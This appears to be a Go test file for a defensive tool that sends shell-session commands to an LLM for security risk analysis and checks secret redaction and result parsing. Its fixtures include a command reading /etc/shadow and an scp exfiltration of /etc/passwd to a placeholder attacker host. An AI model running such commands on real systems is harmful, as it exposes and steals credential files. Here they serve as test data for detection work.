package analyzer

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestOpenRouterAnalyze(t *testing.T) {
	var seenAuth string
	var seenBody seenChatRequest
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuth = r.Header.Get("Authorization")
		if r.URL.Path != "/chat/completions" {
			t.Fatalf("path = %q", r.URL.Path)
		}
		if err := json.NewDecoder(r.Body).Decode(&seenBody); err != nil {
			t.Fatalf("Decode() error = %v", err)
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"read files\",\"risk_level\":\"high\",\"confidence\":\"high\",\"sensitive_data_observed\":\"possible\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenRouter{BaseURL: server.URL, APIKey: "secret"}
	result, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID:       "s1",
		Username:        "alice",
		Model:           "qwen/qwen3.6-flash",
		ReasoningEffort: "low",
		Commands:        []string{"cat /etc/shadow", "export API_KEY=abc123"},
		RuleFindings: []Finding{
			{
				RuleName:  "secret",
				Command:   "export TOKEN=rule-secret",
				RiskLevel: RiskHigh,
				Evidence:  "token=rule-secret",
			},
		},
	})
	if err != nil {
		t.Fatalf("Analyze() error = %v", err)
	}
	if result.RiskLevel != RiskHigh {
		t.Fatalf("RiskLevel = %q", result.RiskLevel)
	}
	if seenAuth != "Bearer secret" {
		t.Fatalf("Authorization = %q", seenAuth)
	}
	if seenBody.ReasoningEffort != "low" {
		t.Fatalf("ReasoningEffort = %q", seenBody.ReasoningEffort)
	}
	if seenBody.ResponseFormat.Type != "json_object" {
		t.Fatalf("ResponseFormat.Type = %q", seenBody.ResponseFormat.Type)
	}
	body, err := json.Marshal(seenBody)
	if err != nil {
		t.Fatalf("Marshal() error = %v", err)
	}
	for _, secret := range []string{"abc123", "rule-secret"} {
		if strings.Contains(string(body), secret) {
			t.Fatalf("request leaked secret %q: %s", secret, body)
		}
	}
}

func TestOpenRouterAnalyzeIncludesSessionSummaries(t *testing.T) {
	var seenBody seenChatRequest
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if err := json.NewDecoder(r.Body).Decode(&seenBody); err != nil {
			t.Fatalf("Decode() error = %v", err)
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"clustered activity\",\"risk_level\":\"medium\",\"confidence\":\"medium\",\"sensitive_data_observed\":\"none\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenRouter{BaseURL: server.URL}
	_, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID:       "s2",
		Username:        "alice",
		Scope:           "requester_investigation",
		Model:           "openai/gpt-5.5-20260423",
		ReasoningEffort: "high",
		SessionSummaries: []Summary{
			{
				SessionID:   "s1",
				Username:    "alice",
				StartedAt:   "2026-06-28T17:00:00Z",
				RiskLevel:   RiskLow,
				SummaryJSON: `{"summary":"listed files"}`,
				FactsJSON:   `{"commands":["ls"]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("Analyze() error = %v", err)
	}
	if len(seenBody.Messages) != 2 {
		t.Fatalf("messages = %#v", seenBody.Messages)
	}
	if seenBody.ReasoningEffort != "high" {
		t.Fatalf("ReasoningEffort = %q", seenBody.ReasoningEffort)
	}
	prompt := seenBody.Messages[1].Content
	for _, want := range []string{"requester_investigation", "session_summaries", "listed files", "source session IDs", "escalation links"} {
		if !strings.Contains(prompt, want) {
			t.Fatalf("prompt missing %q: %s", want, prompt)
		}
	}
}

func TestOpenRouterAnalyzeRejectsInvalidRisk(t *testing.T) {
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"bad\",\"risk_level\":\"spicy\",\"confidence\":\"high\",\"sensitive_data_observed\":\"none\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenRouter{BaseURL: server.URL}
	_, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID: "s1",
		Username:  "alice",
		Model:     "qwen/qwen3.6-flash",
	})
	if err == nil {
		t.Fatal("Analyze() error = nil")
	}
	if !strings.Contains(err.Error(), "risk_level") {
		t.Fatalf("Analyze() error = %v", err)
	}
}

func TestOpenRouterAnalyzeNormalizesSensitiveDataObserved(t *testing.T) {
	tests := []struct {
		name    string
		content string
		want    string
	}{
		{
			name:    "boolean false",
			content: `{"summary":"ok","risk_level":"low","confidence":"high","sensitive_data_observed":false,"findings":[]}`,
			want:    "none",
		},
		{
			name:    "array of strings",
			content: `{"summary":"keys read","risk_level":"high","confidence":"high","sensitive_data_observed":["~/.ssh/id_rsa","/etc/passwd"],"findings":[]}`,
			want:    "~/.ssh/id_rsa, /etc/passwd",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, err := decodeAnalysisResult(tt.content)
			if err != nil {
				t.Fatalf("decodeAnalysisResult() error = %v", err)
			}
			if result.SensitiveDataObserved != tt.want {
				t.Fatalf("SensitiveDataObserved = %q, want %q", result.SensitiveDataObserved, tt.want)
			}
		})
	}
}

func TestOpenRouterAnalyzeNormalizesFindingStringLists(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"exfiltration",
		"risk_level":"high",
		"confidence":"high",
		"sensitive_data_observed":"possible",
		"findings":[{
			"rule_name":"data_exfiltration",
			"command":"scp /etc/passwd attacker@example.invalid:/tmp/passwd",
			"risk_level":"high",
			"categories":"exfiltration",
			"attack_techniques":"T1041",
			"evidence":"External transfer"
		}]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if len(result.Findings) != 1 {
		t.Fatalf("Findings = %#v", result.Findings)
	}
	finding := result.Findings[0]
	if len(finding.Categories) != 1 || finding.Categories[0] != "exfiltration" {
		t.Fatalf("Categories = %#v", finding.Categories)
	}
	if len(finding.AttackTechniques) != 1 || finding.AttackTechniques[0] != "T1041" {
		t.Fatalf("AttackTechniques = %#v", finding.AttackTechniques)
	}
}

type seenChatRequest struct {
	ResponseFormat struct {
		Type string `json:"type"`
	} `json:"response_format"`
	Model           string `json:"model"`
	ReasoningEffort string `json:"reasoning_effort"`
	Messages        []struct {
		Role    string `json:"role"`
		Content string `json:"content"`
	} `json:"messages"`
}
